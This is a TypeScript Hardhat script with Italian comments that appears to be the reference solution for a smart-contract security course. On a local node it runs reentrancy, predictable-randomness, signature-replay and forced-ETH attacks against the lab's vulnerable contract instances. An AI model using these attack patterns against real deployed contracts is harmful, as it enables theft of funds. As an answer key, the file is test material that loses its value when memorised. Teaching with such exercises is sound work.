import { readFile } from "node:fs/promises";

import { network } from "hardhat";

import { riusaFirma } from "./riusa-firma.js";

/**
 * Soluzione di riferimento dei quattro livelli, usata per la prova a mano del frontend e all'orale:
 * attacca sul nodo locale le istanze che lo studente ha creato dal browser. Lo studente "vero"
 * scrive il suo attacco.
 *
 * Gli attacchi sono gli stessi di test/e2e/flusso-completo.test.ts. Lo script non consegna: quello
 * si fa dalla pagina Sfide. Le chiavi sono quelle note degli account di Hardhat, quindi funziona
 * solo in locale.
 *
 * Si lancia con: npx hardhat run scripts/laboratorio/attacca-istanze.ts --network localhost
 * (servono il nodo acceso e npm run deploy:local già fatto).
 */

const { ethers, networkName } = await network.create();

// Senza --network localhost Hardhat usa una rete in memoria, dove le istanze del browser non ci sono.
if (networkName !== "localhost") {
  throw new Error(
    `Le istanze da attaccare sono sulla rete "localhost", non su "${networkName}": aggiungi --network localhost.`,
  );
}

// Deposito nel Caveau e puntata della Lotteria.
const IMPORTO_ATTACCO = ethers.parseEther("0.0001");

// File scritto da npm run deploy:local; qui servono solo questi campi.
const fileDeploy = new URL("../../deployments/localhost.json", import.meta.url);
const deploy: { gauntlet: string; livelli: { id: number; nome: string; slug: string }[] } = JSON.parse(
  await readFile(fileDeploy, "utf8"),
);

// Account n. 1: lo studente, lo stesso importato in MetaMask.
const [, studente] = await ethers.getSigners();
const gauntlet = await ethers.getContractAt("Gauntlet", deploy.gauntlet, studente);

const eventi = await gauntlet.queryFilter(gauntlet.filters.IstanzaCreata(studente.address), 0);
console.log(`Studente ${studente.address}: ${eventi.length} istanze create.`);

for (const evento of eventi) {
  const { idLivello, istanza } = evento.args;
  const livello = deploy.livelli.find(({ id }) => id === Number(idLivello));
  console.log(`\n${livello?.nome ?? `Livello ${idLivello}`} – istanza ${istanza}`);

  if ((await gauntlet.istanze(istanza)).consegnata) {
    console.log("  Già consegnata: saltata.");
    continue;
  }

  const { fabbrica: indirizzoFabbrica } = await gauntlet.livelli(idLivello);
  const fabbrica = await ethers.getContractAt("ILivello", indirizzoFabbrica);
  if (await fabbrica.verifica(istanza, studente.address)) {
    console.log("  Già risolta: saltata, è pronta da consegnare.");
    continue;
  }

  const saldoPrima = await ethers.provider.getBalance(istanza);
  const attaccata = await attacca(livello?.slug, istanza);
  if (!attaccata) {
    console.log("  Livello senza un attacco di riferimento: saltata.");
    continue;
  }
  const saldoDopo = await ethers.provider.getBalance(istanza);
  const verificaDopo = await fabbrica.verifica(istanza, studente.address);

  console.log(`  Saldo:    ${ethers.formatEther(saldoPrima)} → ${ethers.formatEther(saldoDopo)} ETH`);
  // Prima dell'attacco è sempre false: le istanze già risolte sono state saltate qui sopra.
  console.log(`  Verifica: false → ${verificaDopo}`);
}

console.log("\nOra premi Consegna nel browser.");

/**
 * Attacca un'istanza in base al suo livello e aspetta la conferma di ogni transazione.
 *
 * @param slug slug del livello in deployments/localhost.json
 * @param istanza indirizzo dell'istanza da attaccare
 * @returns false se per quello slug non c'è un attacco
 */
async function attacca(slug: string | undefined, istanza: string): Promise<boolean> {
  switch (slug) {
    case "caveau": {
      // Reentrancy: il ladro rientra in preleva finché il Caveau è vuoto.
      const ladro = await ethers.deployContract("LadroCaveau", [istanza], studente);
      await ladro.waitForDeployment();
      const tx = await ladro.attacca({ value: IMPORTO_ATTACCO });
      await tx.wait();
      return true;
    }
    case "lotteria": {
      // Casualità prevedibile: il ladro calcola il numero estratto nella stessa transazione.
      const ladro = await ethers.deployContract("LadroLotteria", [], studente);
      await ladro.waitForDeployment();
      const tx = await ladro.attacca(istanza, { value: IMPORTO_ATTACCO });
      await tx.wait();
      return true;
    }
    case "buono":
      // Riuso della firma: riusaFirma aspetta già ogni transazione.
      await riusaFirma(ethers, istanza);
      return true;
    case "salvadanaio": {
      // ETH forzati: l'attacco avviene nel costruttore, basta il deploy con 1 wei.
      const forzatore = await ethers.deployContract("Forzatore", [istanza], { signer: studente, value: 1n });
      await forzatore.waitForDeployment();
      return true;
    }
    default:
      return false;
  }
}
